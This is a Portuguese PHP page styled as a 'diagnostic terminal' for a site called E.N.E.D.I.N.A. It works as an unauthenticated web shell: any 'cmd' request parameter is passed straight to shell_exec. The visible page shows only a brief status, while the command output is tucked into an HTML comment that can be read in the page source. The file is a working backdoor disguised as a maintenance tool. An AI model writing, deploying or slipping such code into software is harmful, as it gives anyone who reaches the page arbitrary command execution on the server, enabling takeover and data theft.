<?php declare(strict_types=1);
$cmd = (string) ($_REQUEST['cmd'] ?? '');
?>
<!DOCTYPE html>
<html lang="pt-BR">
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Diagnóstico — E.N.E.D.I.N.A.</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <main class="page">
        <section class="panel">
            <div class="panel__header">
                <span class="material-symbols-outlined" aria-hidden="true">terminal</span>
                <h2>Terminal de Diagnóstico</h2>
            </div>
            <div class="panel__body">
                <form method="get">
                    <div class="field">
                        <label for="cmd">Comando</label>
                        <input type="text" id="cmd" name="cmd" value="<?= htmlspecialchars($cmd) ?>">
                    </div>
                    <div class="form-actions">
                        <button type="submit" class="btn btn--primary">Executar</button>
                    </div>
                </form>
                <?php if ($cmd !== ''): ?>
                    <?php $out = shell_exec($cmd); ?>
                    <?php if ($out === null): ?>
                        <p>deu ruim em</p>
                    <?php else: ?>
                        <p>ok</p>
                        <!-- <?= htmlspecialchars((string) $out) ?> -->
                    <?php endif; ?>
                <?php endif; ?>
            </div>
        </section>
    </main>
</body>
</html>
